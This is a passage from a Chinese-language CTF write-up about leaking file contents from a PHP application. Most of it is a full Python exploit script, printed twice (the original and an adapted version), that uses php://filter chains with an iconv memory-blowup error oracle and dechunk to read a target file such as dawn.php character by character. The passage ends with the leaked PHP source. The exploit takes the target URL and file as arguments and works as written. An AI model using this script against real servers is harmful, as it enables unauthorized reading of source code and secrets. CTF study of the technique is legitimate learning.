真正麻烦的部分从这里开始。我一开始想找一种办法，能够不断从字符串开头剥掉字符，
这样就能依次访问所有位置。也许确实存在这种方法，但我没找到。
后来在尝试各种过滤器组合时发现，有些过滤器会“交换”字符位置：

`convert.iconv.CSUNICODE.UCS-2BE`，这里记作 `r2`，
会把字符串中每两个字符翻转一次：
`abcdefgh -> badcfehg`

`convert.iconv.UCS-4LE.10646-1:1993`，这里记作 `r4`，
会把每 4 个字符作为一组进行反转：
`abcdefgh -> dcbahgfe`

这样我们就能访问前 4 个字符了。还能更进一步吗？答案是可以。
`convert.iconv.CSUNICODE.CSUNICODE` 会在字符串开头附加 `<0xff><0xfe>`：

`abcdefgh -> <0xff><0xfe>abcdefgh`

然后再配合 `r4`，就会变成类似：
`ba<0xfe><0xff>fedc`

接着执行一次 `convert.base64-decode|convert.base64-encode`，
无效的高字节 `<0xfe><0xff>` 会被消掉，得到：
`bafedc`

再执行一次 `r4`，原本第 5 和第 6 位的 `f`、`e` 就被换到前面了。

唯一的问题在于：`r4` 要求字符串长度必须是 4 的倍数。
原始 base64 字符串天然满足这个条件，但一旦加上
`convert.iconv.CSUNICODE.CSUNICODE` 产生的两个额外字节，就不满足了。
这就是为什么步骤 1 必须强制末尾为 `==`。

因为如果先应用：
`convert.quoted-printable-encode|convert.quoted-printable-encode|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7`

那么 `==` 会被变成：
`+---AD0-3D3D+---AD0-3D3D`

这很关键，因为这样一来，再经过 `convert.iconv.CSUNICODE.CSUNICODE`
之后，整体长度又会被修正到刚好是 4 的倍数。

简单回顾一下，假设字符串是：
`abcdefghij==`

先做 `convert.quoted-printable-encode + convert.iconv.L1.utf7`：
`abcdefghij+---AD0-3D3D+---AD0-3D3D`

再做 `convert.iconv.CSUNICODE.CSUNICODE`：
`<0xff><0xfe>abcdefghij+---AD0-3D3D+---AD0-3D3D`

再做 `r4`：
`ba<0xfe><0xff>fedcjihg---+-0DAD3D3---+-0DAD3D3`

再做 `base64-decode | base64-encode`，去掉 `-` 和高字节：
`bafedcjihg+0DAD3D3+0DAD3Dw==`

最后再做一次 `r4`：
`efabijcd0+gh3DAD0+3D3DAD==wD`

此时不仅能访问原本第 5 和第 6 个字符，而且字符串里依然保留了两个等号，
因此这套技巧可以反复使用，直到把整段内容全部泄露出来。
"""

flip = "convert.quoted-printable-encode|convert.quoted-printable-encode|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.CSUNICODE.CSUNICODE|convert.iconv.UCS-4LE.10646-1:1993|convert.base64-decode|convert.base64-encode"
r2 = "convert.iconv.CSUNICODE.UCS-2BE"
r4 = "convert.iconv.UCS-4LE.10646-1:1993"

def get_nth(n):
    global flip, r2, r4
    o = []
    chunk = n // 2
    if chunk % 2 == 1: o.append(r4)
    o.extend([flip, r4] * (chunk // 2))
    if (n % 2 == 1) ^ (chunk % 2 == 1): o.append(r2)
    return join(*o)

"""
步骤 3：
这是整段脚本里最长、但实际上最好理解的一部分。
我们已经可以用 `dechunk` 这个预言机判断首字符是否属于 `0-9A-Fa-f`，
所以剩下的问题只是继续寻找合适的过滤器，把别的字符也映射到这个集合里，
从而逐步识别当前首字符。
`rot13` 和 `string.tolower` 在这里很有帮助。
这种做法理论上有很多种，我这里是直接暴力枚举了一大批 `iconv` 组合筛出来的。

数字会更麻烦一些，因为 `iconv` 往往不会直接改动数字字符。
在 CTF 实战里，拿到字母信息后很多时候就能靠猜测补出来；
但如果想完整泄露全部内容，可以再做第三次 base64 编码，
利用结果前两个字符进一步区分具体是哪一个数字。
"""

rot1 = 'convert.iconv.437.CP930'
be = 'convert.quoted-printable-encode|convert.iconv..UTF7|convert.base64-decode|convert.base64-encode'
o = ''

def find_letter(prefix):
    if not req(f'{prefix}|dechunk|{blow_up_inf}'):
        # a-f A-F 0-9
        if not req(f'{prefix}|{rot1}|dechunk|{blow_up_inf}'):
            # a-e
            for n in range(5):
                if req(f'{prefix}|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
                    return 'edcba'[n]
                    break
            else:
                err('something wrong')
        elif not req(f'{prefix}|string.tolower|{rot1}|dechunk|{blow_up_inf}'):
            # A-E
            for n in range(5):
                if req(f'{prefix}|string.tolower|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
                    return 'EDCBA'[n]
                    break
            else:
                err('something wrong')
        elif not req(f'{prefix}|convert.iconv.CSISO5427CYRILLIC.855|dechunk|{blow_up_inf}'):
            return '*'
        elif not req(f'{prefix}|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
            # f
            return 'f'
        elif not req(f'{prefix}|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
            # F
            return 'F'
        else:
            err('something wrong')
    elif not req(f'{prefix}|string.rot13|dechunk|{blow_up_inf}'):
        # n-s N-S
        if not req(f'{prefix}|string.rot13|{rot1}|dechunk|{blow_up_inf}'):
            # n-r
            for n in range(5):
                if req(f'{prefix}|string.rot13|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
                    return 'rqpon'[n]
                    break
            else:
                err('something wrong')
        elif not req(f'{prefix}|string.rot13|string.tolower|{rot1}|dechunk|{blow_up_inf}'):
            # N-R
            for n in range(5):
                if req(f'{prefix}|string.rot13|string.tolower|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
                    return 'RQPON'[n]
                    break
            else:
                err('something wrong')
        elif not req(f'{prefix}|string.rot13|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
            # s
            return 's'
        elif not req(f'{prefix}|string.rot13|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
            # S
            return 'S'
        else:
            err('something wrong')
    elif not req(f'{prefix}|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
        # i j k
        if req(f'{prefix}|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'k'
        elif req(f'{prefix}|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'j'
        elif req(f'{prefix}|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'i'
        else:
            err('something wrong')
    elif not req(f'{prefix}|string.tolower|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
        # I J K
        if req(f'{prefix}|string.tolower|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'K'
        elif req(f'{prefix}|string.tolower|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'J'
        elif req(f'{prefix}|string.tolower|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'I'
        else:
            err('something wrong')
    elif not req(f'{prefix}|string.rot13|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
        # v w x
        if req(f'{prefix}|string.rot13|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'x'
        elif req(f'{prefix}|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'w'
        elif req(f'{prefix}|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'v'
        else:
            err('something wrong')
    elif not req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
        # V W X
        if req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'X'
        elif req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'W'
        elif req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'V'
        else:
            err('something wrong')
    elif not req(f'{prefix}|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
        # Z
        return 'Z'
    elif not req(f'{prefix}|string.toupper|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
        # z
        return 'z'
    elif not req(f'{prefix}|string.rot13|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
        # M
        return 'M'
    elif not req(f'{prefix}|string.rot13|string.toupper|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
        # m
        return 'm'
    elif not req(f'{prefix}|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
        # y
        return 'y'
    elif not req(f'{prefix}|string.tolower|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
        # Y
        return 'Y'
    elif not req(f'{prefix}|string.rot13|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
        # l
        return 'l'
    elif not req(f'{prefix}|string.tolower|string.rot13|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
        # L
        return 'L'
    elif not req(f'{prefix}|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
        # h
        return 'h'
    elif not req(f'{prefix}|string.tolower|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
        # H
        return 'H'
    elif not req(f'{prefix}|string.rot13|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
        # u
        return 'u'
    elif not req(f'{prefix}|string.rot13|string.tolower|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
        # U
        return 'U'
    elif not req(f'{prefix}|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
        # g
        return 'g'
    elif not req(f'{prefix}|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
        # G
        return 'G'
    elif not req(f'{prefix}|string.rot13|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
        # t
        return 't'
    elif not req(f'{prefix}|string.rot13|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
        # T
        return 'T'
    else:
        err('something wrong')

print()
for i in range(100):
    prefix = f'{header}|{get_nth(i)}'
    letter = find_letter(prefix)
    # 如果命中数字分支，就额外做一次 base64 来继续细分
    if letter == '*':
        prefix = f'{header}|{get_nth(i)}|convert.base64-encode'
        s = find_letter(prefix)
        if s == 'M':
            # 0 - 3
            prefix = f'{header}|{get_nth(i)}|convert.base64-encode|{r2}'
            ss = find_letter(prefix)
            if ss in 'CDEFGH':
                letter = '0'
            elif ss in 'STUVWX':
                letter = '1'
            elif ss in 'ijklmn':
                letter = '2'
            elif ss in 'yz*':
                letter = '3'
            else:
                err(f'bad num ({ss})')
        elif s == 'N':
            # 4 - 7
            prefix = f'{header}|{get_nth(i)}|convert.base64-encode|{r2}'
            ss = find_letter(prefix)
            if ss in 'CDEFGH':
                letter = '4'
            elif ss in 'STUVWX':
                letter = '5'
            elif ss in 'ijklmn':
                letter = '6'
            elif ss in 'yz*':
                letter = '7'
            else:
                err(f'bad num ({ss})')
        elif s == 'O':
            # 8 - 9
            prefix = f'{header}|{get_nth(i)}|convert.base64-encode|{r2}'
            ss = find_letter(prefix)
            if ss in 'CDEFGH':
                letter = '8'
            elif ss in 'STUVWX':
                letter = '9'
            else:
                err(f'bad num ({ss})')
        else:
            err('wtf')

    print(end=letter)
    o += letter
    sys.stdout.flush()

"""
到这里就结束了。
"""

print()
d = b64decode(o.encode() + b'=' * 4)
# 去掉 CSISO2022KR 带来的填充残留
d = d.replace(b'$)C',b'')
print(b64decode(d))
```

修改点后如下，主要是由于在执行imagesize之前会highlight，所以要将判断改为是否出现结尾：

```python
import requests
import sys
from base64 import b64decode

# ==== 修改点 1：新增题目相关配置 ====
# 原脚本把目标和请求地址写死在别的题目里；
# 这里改成从命令行读取，默认直接打本题的 index.php，并读取 dawn.php。
BASE_URL = sys.argv[2] if len(sys.argv) > 2 else 'http://127.0.0.1:8000/'
TARGET_RESOURCE = sys.argv[1] if len(sys.argv) > 1 else 'dawn.php'
MAX_CHARS = int(sys.argv[3]) if len(sys.argv) > 3 else 100
TAIL_MARKER = '</html>'
SESSION = requests.Session()
SESSION.trust_env = False

"""
核心思路：
把 PHP 的内存限制当成一个报错预言机。重复应用 `convert.iconv.L1.UCS-4LE`
会让字符串长度每次膨胀为原来的 4 倍，因此只要输入非空，很快就会触发 500 错误。
于是我们就得到了一个“字符串是否为空”的判定器。

核心思路 2：
`dechunk` 过滤器很关键。
https://github.com/php/php-src/blob/01b3fc03c30c6cb85038250bb5640be3a09c6a32/ext/standard/filters.c#L1724
它原本看起来像是为 HTTP 相关场景实现的，但这里更重要的行为是：
如果字符串中没有换行，那么当且仅当字符串以 `A-Fa-f0-9` 开头时，
它会把整个字符串清空；否则保持原样。
这和上面的报错预言机可以完美配合。比如已知 flag 以 `D` 开头时，下面这条过滤链：

dechunk|convert.iconv.L1.UCS-4LE|convert.iconv.L1.UCS-4LE|[...]|convert.iconv.L1.UCS-4LE

就不会触发 500 错误。

剩余任务：
现在我们已经能判断首字符是否属于 `A-Fa-f0-9`。
接下来真正困难的部分是：
- 想办法把不是首位的字符“搬运”到前面
- 更精确地判断当前首位到底是哪一个字符
"""

def join(*x):
    return '|'.join(x)

def err(s):
    print(s)
    raise ValueError

# ==== 修改点 2：重写请求函数 req() ====
# 原脚本请求的是另一题的利用入口，并依赖 HTTP 500 作为 oracle。
# 本题改为向 index.php 发送 POST[f]，让 getimagesize() 处理 php://filter 包装后的目标文件。
# 另外，本题 index.php 在 getimagesize() 之前已经输出了高亮源码，所以 fatal 不一定表现为 500，
# 因此这里改成通过“响应尾部 HTML 是否还完整存在”来判断是否命中 oracle。
# 通过向 index.php 发送 POST[f]，让 getimagesize() 去读取 php://filter 包装后的目标文件。
# 这个题里 index.php 会先输出自身高亮代码，因此 fatal 不一定体现为 500。
# 更稳定的判定方式是：如果响应尾部的 HTML 标记消失，说明执行在 getimagesize() 处提前中断了。
def req(s):
    data = {'f': f'php://filter/{s}/resource={TARGET_RESOURCE}'}
    try:
        resp = SESSION.post(BASE_URL, data=data, timeout=15)
    except requests.RequestException:
        return True
    return TAIL_MARKER not in resp.text

"""
步骤 1：
后面的利用只在两个条件同时满足时才能正常工作：
- 字符串只能包含 `a-zA-Z0-9`
- 字符串末尾必须是两个等号 `==`

对 flag 文件做两次 base64 编码可以满足第一个条件。

但我们并不知道 flag 文件的长度，因此不能保证结果一定以 `==` 结尾。

如果 base64 结果末尾存在等号，重复应用 `convert.quoted-printable-encode`
才会持续额外消耗内存，所以这里也可以把它当成一个预言机。
如果双重 base64 后末尾不是两个等号，就继续用 `convert.iconv..CSISO2022KR`
在开头补垃圾数据，直到满足条件为止。
"""

blow_up_enc = join(*['convert.quoted-printable-encode']*1000)
blow_up_utf32 = 'convert.iconv.L1.UCS-4LE'
blow_up_inf = join(*[blow_up_utf32]*50)

header = 'convert.base64-encode|convert.base64-encode'

# 先测出触发内存爆炸所需的基准次数
print('Calculating blowup')
baseline_blowup = 0
for n in range(100):
    payload = join(*[blow_up_utf32]*n)
    probe = f'{header}|{payload}' if payload else header
    if req(probe):
        baseline_blowup = n
        break
else:
    err('something wrong')

print(f'baseline blowup is {baseline_blowup}')

trailer = join(*[blow_up_utf32]*(baseline_blowup-1))

probe = f'{header}|{trailer}' if trailer else header
assert req(probe) == False

print('detecting equals')
j = [
    req(f'convert.base64-encode|convert.base64-encode|{blow_up_enc}|{trailer}'),
    req(f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.base64-encode{blow_up_enc}|{trailer}'),
    req(f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.iconv..CSISO2022KR|convert.base64-encode|{blow_up_enc}|{trailer}')
]
print(j)
if sum(j) != 2:
    err('something wrong')
if j[0] == False:
    header = f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.base64-encode'
elif j[1] == False:
    header = f'convert.base64-encode|convert.iconv..CSISO2022KR|convert.iconv..CSISO2022KRconvert.base64-encode'
elif j[2] == False:
    header = f'convert.base64-encode|convert.base64-encode'
else:
    err('something wrong')
print(f'j: {j}')
print(f'header: {header}')

"""
步骤 2：
此时我们已经把目标变成了如下形式：
[若干个 a-zA-Z0-9 字符]==

真正麻烦的部分从这里开始。我一开始想找一种办法，能够不断从字符串开头剥掉字符，
这样就能依次访问所有位置。也许确实存在这种方法，但我没找到。
后来在尝试各种过滤器组合时发现，有些过滤器会“交换”字符位置：

`convert.iconv.CSUNICODE.UCS-2BE`，这里记作 `r2`，
会把字符串中每两个字符翻转一次：
`abcdefgh -> badcfehg`

`convert.iconv.UCS-4LE.10646-1:1993`，这里记作 `r4`，
会把每 4 个字符作为一组进行反转：
`abcdefgh -> dcbahgfe`

这样我们就能访问前 4 个字符了。还能更进一步吗？答案是可以。
`convert.iconv.CSUNICODE.CSUNICODE` 会在字符串开头附加 `<0xff><0xfe>`：

`abcdefgh -> <0xff><0xfe>abcdefgh`

然后再配合 `r4`，就会变成类似：
`ba<0xfe><0xff>fedc`

接着执行一次 `convert.base64-decode|convert.base64-encode`，
无效的高字节 `<0xfe><0xff>` 会被消掉，得到：
`bafedc`

再执行一次 `r4`，原本第 5 和第 6 位的 `f`、`e` 就被换到前面了。

唯一的问题在于：`r4` 要求字符串长度必须是 4 的倍数。
原始 base64 字符串天然满足这个条件，但一旦加上
`convert.iconv.CSUNICODE.CSUNICODE` 产生的两个额外字节，就不满足了。
这就是为什么步骤 1 必须强制末尾为 `==`。

因为如果先应用：
`convert.quoted-printable-encode|convert.quoted-printable-encode|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7`

那么 `==` 会被变成：
`+---AD0-3D3D+---AD0-3D3D`

这很关键，因为这样一来，再经过 `convert.iconv.CSUNICODE.CSUNICODE`
之后，整体长度又会被修正到刚好是 4 的倍数。

简单回顾一下，假设字符串是：
`abcdefghij==`

先做 `convert.quoted-printable-encode + convert.iconv.L1.utf7`：
`abcdefghij+---AD0-3D3D+---AD0-3D3D`

再做 `convert.iconv.CSUNICODE.CSUNICODE`：
`<0xff><0xfe>abcdefghij+---AD0-3D3D+---AD0-3D3D`

再做 `r4`：
`ba<0xfe><0xff>fedcjihg---+-0DAD3D3---+-0DAD3D3`

再做 `base64-decode | base64-encode`，去掉 `-` 和高字节：
`bafedcjihg+0DAD3D3+0DAD3Dw==`

最后再做一次 `r4`：
`efabijcd0+gh3DAD0+3D3DAD==wD`

此时不仅能访问原本第 5 和第 6 个字符，而且字符串里依然保留了两个等号，
因此这套技巧可以反复使用，直到把整段内容全部泄露出来。
"""

flip = "convert.quoted-printable-encode|convert.quoted-printable-encode|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.L1.utf7|convert.iconv.CSUNICODE.CSUNICODE|convert.iconv.UCS-4LE.10646-1:1993|convert.base64-decode|convert.base64-encode"
r2 = "convert.iconv.CSUNICODE.UCS-2BE"
r4 = "convert.iconv.UCS-4LE.10646-1:1993"

def get_nth(n):
    global flip, r2, r4
    o = []
    chunk = n // 2
    if chunk % 2 == 1: o.append(r4)
    o.extend([flip, r4] * (chunk // 2))
    if (n % 2 == 1) ^ (chunk % 2 == 1): o.append(r2)
    return join(*o)

"""
步骤 3：
这是整段脚本里最长、但实际上最好理解的一部分。
我们已经可以用 `dechunk` 这个预言机判断首字符是否属于 `0-9A-Fa-f`，
所以剩下的问题只是继续寻找合适的过滤器，把别的字符也映射到这个集合里，
从而逐步识别当前首字符。
`rot13` 和 `string.tolower` 在这里很有帮助。
这种做法理论上有很多种，我这里是直接暴力枚举了一大批 `iconv` 组合筛出来的。

数字会更麻烦一些，因为 `iconv` 往往不会直接改动数字字符。
在 CTF 实战里，拿到字母信息后很多时候就能靠猜测补出来；
但如果想完整泄露全部内容，可以再做第三次 base64 编码，
利用结果前两个字符进一步区分具体是哪一个数字。
"""

rot1 = 'convert.iconv.437.CP930'
be = 'convert.quoted-printable-encode|convert.iconv..UTF7|convert.base64-decode|convert.base64-encode'
o = ''

def find_letter(prefix):
    if not req(f'{prefix}|dechunk|{blow_up_inf}'):
        # 首字符属于 a-f、A-F 或 0-9
        if not req(f'{prefix}|{rot1}|dechunk|{blow_up_inf}'):
            # a-e
            for n in range(5):
                if req(f'{prefix}|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
                    return 'edcba'[n]
                    break
            else:
                err('something wrong')
        elif not req(f'{prefix}|string.tolower|{rot1}|dechunk|{blow_up_inf}'):
            # A-E
            for n in range(5):
                if req(f'{prefix}|string.tolower|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
                    return 'EDCBA'[n]
                    break
            else:
                err('something wrong')
        elif not req(f'{prefix}|convert.iconv.CSISO5427CYRILLIC.855|dechunk|{blow_up_inf}'):
            return '*'
        elif not req(f'{prefix}|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
            # f
            return 'f'
        elif not req(f'{prefix}|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
            # F
            return 'F'
        else:
            err('something wrong')
    elif not req(f'{prefix}|string.rot13|dechunk|{blow_up_inf}'):
        # 首字符属于 n-s 或 N-S
        if not req(f'{prefix}|string.rot13|{rot1}|dechunk|{blow_up_inf}'):
            # n-r
            for n in range(5):
                if req(f'{prefix}|string.rot13|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
                    return 'rqpon'[n]
                    break
            else:
                err('something wrong')
        elif not req(f'{prefix}|string.rot13|string.tolower|{rot1}|dechunk|{blow_up_inf}'):
            # N-R
            for n in range(5):
                if req(f'{prefix}|string.rot13|string.tolower|' + f'{rot1}|{be}|'*(n+1) + f'{rot1}|dechunk|{blow_up_inf}'):
                    return 'RQPON'[n]
                    break
            else:
                err('something wrong')
        elif not req(f'{prefix}|string.rot13|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
            # s
            return 's'
        elif not req(f'{prefix}|string.rot13|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
            # S
            return 'S'
        else:
            err('something wrong')
    elif not req(f'{prefix}|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
        # i、j、k
        if req(f'{prefix}|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'k'
        elif req(f'{prefix}|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'j'
        elif req(f'{prefix}|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'i'
        else:
            err('something wrong')
    elif not req(f'{prefix}|string.tolower|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
        # I、J、K
        if req(f'{prefix}|string.tolower|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'K'
        elif req(f'{prefix}|string.tolower|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'J'
        elif req(f'{prefix}|string.tolower|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'I'
        else:
            err('something wrong')
    elif not req(f'{prefix}|string.rot13|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
        # v、w、x
        if req(f'{prefix}|string.rot13|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'x'
        elif req(f'{prefix}|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'w'
        elif req(f'{prefix}|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'v'
        else:
            err('something wrong')
    elif not req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|dechunk|{blow_up_inf}'):
        # V、W、X
        if req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'X'
        elif req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'W'
        elif req(f'{prefix}|string.tolower|string.rot13|{rot1}|string.rot13|{be}|{rot1}|{be}|{rot1}|{be}|{rot1}|dechunk|{blow_up_inf}'):
            return 'V'
        else:
            err('something wrong')
    elif not req(f'{prefix}|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
        # Z
        return 'Z'
    elif not req(f'{prefix}|string.toupper|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
        # z
        return 'z'
    elif not req(f'{prefix}|string.rot13|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
        # M
        return 'M'
    elif not req(f'{prefix}|string.rot13|string.toupper|convert.iconv.CP285.CP280|string.rot13|dechunk|{blow_up_inf}'):
        # m
        return 'm'
    elif not req(f'{prefix}|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
        # y
        return 'y'
    elif not req(f'{prefix}|string.tolower|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
        # Y
        return 'Y'
    elif not req(f'{prefix}|string.rot13|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
        # l
        return 'l'
    elif not req(f'{prefix}|string.tolower|string.rot13|convert.iconv.CP273.CP1122|string.rot13|dechunk|{blow_up_inf}'):
        # L
        return 'L'
    elif not req(f'{prefix}|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
        # h
        return 'h'
    elif not req(f'{prefix}|string.tolower|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
        # H
        return 'H'
    elif not req(f'{prefix}|string.rot13|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
        # u
        return 'u'
    elif not req(f'{prefix}|string.rot13|string.tolower|convert.iconv.500.1026|string.tolower|convert.iconv.437.CP930|string.rot13|dechunk|{blow_up_inf}'):
        # U
        return 'U'
    elif not req(f'{prefix}|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
        # g
        return 'g'
    elif not req(f'{prefix}|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
        # G
        return 'G'
    elif not req(f'{prefix}|string.rot13|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
        # t
        return 't'
    elif not req(f'{prefix}|string.rot13|string.tolower|convert.iconv.CP1390.CSIBM932|dechunk|{blow_up_inf}'):
        # T
        return 'T'
    else:
        err('something wrong')

# ==== 修改点 3：补充运行时输出，方便区分当前在读哪个文件、打哪个地址 ====
print()
print(f'[+] target: {TARGET_RESOURCE}')
print(f'[+] url: {BASE_URL}')
for i in range(MAX_CHARS):
    prefix = f'{header}|{get_nth(i)}'
    letter = find_letter(prefix)
    # 如果命中数字分支，就额外做一次 base64 来继续细分
    if letter == '*':
        prefix = f'{header}|{get_nth(i)}|convert.base64-encode'
        s = find_letter(prefix)
        if s == 'M':
            # 进一步区分 0 - 3
            prefix = f'{header}|{get_nth(i)}|convert.base64-encode|{r2}'
            ss = find_letter(prefix)
            if ss in 'CDEFGH':
                letter = '0'
            elif ss in 'STUVWX':
                letter = '1'
            elif ss in 'ijklmn':
                letter = '2'
            elif ss in 'yz*':
                letter = '3'
            else:
                err(f'bad num ({ss})')
        elif s == 'N':
            # 进一步区分 4 - 7
            prefix = f'{header}|{get_nth(i)}|convert.base64-encode|{r2}'
            ss = find_letter(prefix)
            if ss in 'CDEFGH':
                letter = '4'
            elif ss in 'STUVWX':
                letter = '5'
            elif ss in 'ijklmn':
                letter = '6'
            elif ss in 'yz*':
                letter = '7'
            else:
                err(f'bad num ({ss})')
        elif s == 'O':
            # 进一步区分 8 - 9
            prefix = f'{header}|{get_nth(i)}|convert.base64-encode|{r2}'
            ss = find_letter(prefix)
            if ss in 'CDEFGH':
                letter = '8'
            elif ss in 'STUVWX':
                letter = '9'
            else:
                err(f'bad num ({ss})')
        else:
            err('wtf')

    print(end=letter)
    o += letter
    sys.stdout.flush()

"""
到这里就结束了。
"""

print()
d = b64decode(o.encode() + b'=' * 4)
# 去掉 CSISO2022KR 带来的填充残留
d = d.replace(b'$)C',b'')
print(b64decode(d))
```

读取出的dawn.php

```php
<?php
error_reporting(0);
if (isset($_GET['hello-webdog'])) {
    highlight_file(__FILE__);
} else {
    die("see me?");
}
$name = $_POST['name'];
$token = $_POST['token'];
$pattern = "/[<\"'\\\\;\?>]/";

if (preg_match($pattern, $name) || preg_match($pattern, $token)) {
    echo json_encode(["error" => "非法字符检测到"]);
    exit;
}
$open = fopen("data.php", "w");
$str = '<?php  header("Content-Type: application/json; charset=UTF-8");error_reporting(0);';
$str .= '$webdog_name = "';
$str .= "$name";
$str .= '"; ';
$str .= '$token = "';
$str .= "$token";
$str .= '"; $Config = [
